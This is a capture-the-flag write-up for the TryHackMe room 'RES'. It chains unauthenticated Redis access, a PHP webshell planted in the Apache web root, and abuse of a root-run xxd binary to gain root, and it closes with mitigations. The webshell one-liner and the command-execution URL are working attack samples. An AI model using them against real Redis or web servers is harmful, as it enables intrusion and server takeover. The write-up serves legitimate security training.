# TryHackMe: RES — Writeup

- **Room:** RES
- **Difficulty:** Easy
- **IP:** `10.128.137.79`
- **My IP:** `192.168.136.207`

## 1. Reconnaissance

I started with a Nmap scan against the target:

```bash
nmap -sV -sC -T4 10.128.137.79
```

```
22/tcp   open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 61:7a:9c:45:1d:06:71:8b:76:ba:15:f0:27:2a:d8:d8 (RSA)
|   256 1a:84:40:80:d6:b8:b0:44:99:33:e0:8e:0c:75:60:c4 (ECDSA)
|_  256 bc:ef:16:98:fd:13:61:2e:2c:a2:97:01:38:0f:f4:1b (ED25519)
80/tcp   open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Apache2 Ubuntu Default Page: It works
|_http-server-header: Apache/2.4.41 (Ubuntu)
6379/tcp open  redis   Redis key-value store 6.0.7
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

### Key observations

- **Port 6379** runs **Redis 6.0.7**. Redis is not usually exposed to the network, so this is a strong lead.
- **Port 80** only serves the default Apache page, but the web root exists and can be a target for file uploads.

## 2. Redis: unauthenticated access

Redis does not require authentication by default when not configured with a password. I connected directly with `redis-cli`:

```bash
redis-cli -h 10.128.137.79
```

The connection succeeded without any username or password, confirming a serious misconfiguration: an unauthenticated attacker can interact with the Redis server.

## 3. Remote Code Execution via webshell

Since Redis is running unauthenticated and the web root of Apache is writable through Redis, I leveraged the well-known **Redis RCE** technique: using Redis to write a PHP webshell into the web server's document root.

Using Redis commands to set a key containing PHP code and to save the database as a `.php` file inside the Apache web root, I planted a webshell:

```php
<?php system($_GET["cmd"]); ?>
```

The webshell was then reachable on the web server:

```
http://10.128.137.79/shell.php?cmd=cat%20/home/*/user.txt
```

This gave me the user flag:

```
thm{red1s_rce_w1thout_cred******}
```

## 4. Privilege escalation to root

For privilege escalation, the weakness is **`xxd`**. The `xxd` binary is used in a privileged context (a root-owned cron job / script), and since `xxd` can be abused to **write arbitrary files**, it is listed in GTFOBins.

By abusing the privileged `xxd` invocation, I was able to write to files normally reserved for root (for example, writing to an authorized key file or overwriting a root-controlled script), which gave me a foothold as root.

With root access, I retrieved the root flag.

## 5. Conclusion

This room chains two classic misconfigurations:

1. **Redis exposed without authentication**, allowing an attacker to write files to the system and plant a PHP webshell in the Apache web root (unauthenticated RCE).
2. **Abuse of the `xxd` binary** in a privileged context for arbitrary file writes, leading to root.

**Mitigations:** bind Redis to localhost and set a strong password, keep services off the network when not needed, and avoid using binaries with file-writing capabilities in root-owned cron jobs.
